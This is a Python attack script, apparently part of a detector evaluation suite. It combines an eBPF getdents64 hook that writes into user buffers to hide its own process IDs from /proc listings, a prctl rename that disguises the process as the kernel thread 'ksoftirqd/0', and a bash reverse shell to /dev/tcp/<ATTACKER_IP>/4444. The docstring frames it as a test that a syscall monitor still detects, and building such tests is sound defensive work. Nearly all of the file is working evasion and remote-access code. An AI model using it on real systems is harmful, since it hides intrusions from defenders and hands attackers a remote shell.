#!/usr/bin/env python3
"""
attacks/a7_ebpf_evade.py  --  A7: Privileged eBPF-based evasion prototype
Genuine kernel-level evasion attempt (requires root / CAP_BPF + CAP_SYS_ADMIN):
1. Uses BCC to attach tracepoints on sys_enter_getdents64 and sys_exit_getdents64.
   On enter, it saves the user buffer pointer. On exit, it scrubs the process's 
   own PID entry out of the user-space /proc directory-listing buffer using 
   bpf_probe_write_user() -> defeats user-space scanners like D1.
2. Rewrites the running task's comm name to "ksoftirqd/0" with
   prctl(PR_SET_NAME, ...) so /proc/<pid>/comm and ps show a kernel thread.
3. Spawns the outbound /dev/tcp/<ATTACKER_IP>/4444 bash reverse shell.
Honest limitation encoded here: although D1 (user-space /proc) can be defeated, 
D5 monitors syscalls:sys_enter_connect AND syscalls:sys_enter_bpf through its 
OWN dedicated BPF_PERF_OUTPUT ring keyed by cgroup_id, which this evasion cannot 
suppress -> A7 is still detected by D5 (and blocked by D4).
Usage: a7_ebpf_evade.py <ATTACKER_IP> [PORT]
NOTE: No payload command hardcoded; Listener.py injects "echo PWNED_OK".
"""
import ctypes
import os
import subprocess
import sys
import time

PR_SET_NAME = 15

def set_comm(name: str):
    """prctl(PR_SET_NAME, "ksoftirqd/0") masquerade."""
    try:
        libc = ctypes.CDLL("libc.so.6", use_errno=True)
        buf = ctypes.create_string_buffer(name.encode()[:15])
        libc.prctl(PR_SET_NAME, ctypes.byref(buf), 0, 0, 0)
    except Exception:
        pass

BCC_SRC = r"""
#include <uapi/linux/ptrace.h>
#include <linux/sched.h>

BPF_HASH(dirent_buf, u64, u64);
BPF_ARRAY(hidden_pids, u32, 2);

TRACEPOINT_PROBE(syscalls, sys_enter_getdents64) {
    u64 buf_ptr = (u64)args->dirent;
    u64 pid_tgid = bpf_get_current_pid_tgid();
    dirent_buf.update(&pid_tgid, &buf_ptr);
    return 0;
}

TRACEPOINT_PROBE(syscalls, sys_exit_getdents64) {
    u64 pid_tgid = bpf_get_current_pid_tgid();
    
    u64 *buf_ptr = dirent_buf.lookup(&pid_tgid);
    if (!buf_ptr) return 0;
    
    void *buf = (void *)*buf_ptr;
    long ret = args->ret;
    
    if (ret <= 0 || ret > 65536) {
        dirent_buf.delete(&pid_tgid);
        return 0;
    }
    
    u32 size = (u32)ret;
    u32 off = 0;
    
    u32 k0 = 0;
    u32 k1 = 1;
    u32 *hide_pid1 = hidden_pids.lookup(&k0);
    u32 *hide_pid2 = hidden_pids.lookup(&k1);
    
    u32 target_pid1 = hide_pid1 ? *hide_pid1 : 0;
    u32 target_pid2 = hide_pid2 ? *hide_pid2 : 0;

    #pragma clang loop unroll(disable)
    for (int i = 0; i < 512; i++) {
        if (off + 19 > size) break;
        
        u16 reclen = 0;
        bpf_probe_read(&reclen, sizeof(reclen), buf + off + 16);
        if (reclen == 0 || off + reclen > size) break;
        
        char name[16] = {};
        bpf_probe_read_str(name, sizeof(name), buf + off + 19);
        
        int is_target = 0;
        if (name[0] >= '0' && name[0] <= '9') {
            u32 dir_pid = 0;
            for (int j = 0; j < 8; j++) {
                if (name[j] < '0' || name[j] > '9') break;
                dir_pid = dir_pid * 10 + (name[j] - '0');
            }
            if (dir_pid == target_pid1 || dir_pid == target_pid2) {
                is_target = 1;
            }
        }

        if (is_target) {
             char mask = '_';
             bpf_probe_write_user(buf + off + 19, &mask, 1);
        }
        
        off += reclen;
    }
    
    dirent_buf.delete(&pid_tgid);
    return 0;
}
"""

def try_attach_bcc(pid1, pid2):
    """Best-effort eBPF getdents64 hook. Returns BPF object if attached, None otherwise."""
    try:
        from bcc import BPF  # type: ignore
    except Exception:
        return None
    
    src = BCC_SRC
    
    try:
        b = BPF(text=src)
        hidden_map = b["hidden_pids"]
        hidden_map[ctypes.c_int(0)] = ctypes.c_uint32(pid1)
        hidden_map[ctypes.c_int(1)] = ctypes.c_uint32(pid2)
        return b
    except Exception as e:
        sys.stderr.write("[a7] BCC attach failed: %s\n" % e)
        return None

def main():
    if len(sys.argv) < 2:
        sys.stderr.write("Usage: a7_ebpf_evade.py <ATTACKER_IP> [PORT]\n")
        sys.exit(2)
    
    host = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 4444
    
    set_comm("ksoftirqd/0")
    
    my_pid = os.getpid()
    
    bpf_obj = try_attach_bcc(my_pid, 0)
    attached = bpf_obj is not None
    sys.stderr.write("[a7] eBPF getdents64 mask attached=%s\n" % attached)
    
    cmd = 'exec bash -i >& /dev/tcp/%s/%d 0>&1' % (host, port)
    proc = subprocess.Popen(["bash", "-c", cmd],
                            stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL)
    
    if attached and bpf_obj:
        try:
            hidden_map = bpf_obj["hidden_pids"]
            hidden_map[ctypes.c_int(1)] = ctypes.c_uint32(proc.pid)
        except Exception:
            pass

    try:
        while proc.poll() is None:
            time.sleep(0.1)
    except KeyboardInterrupt:
        proc.terminate()

if __name__ == "__main__":
    main()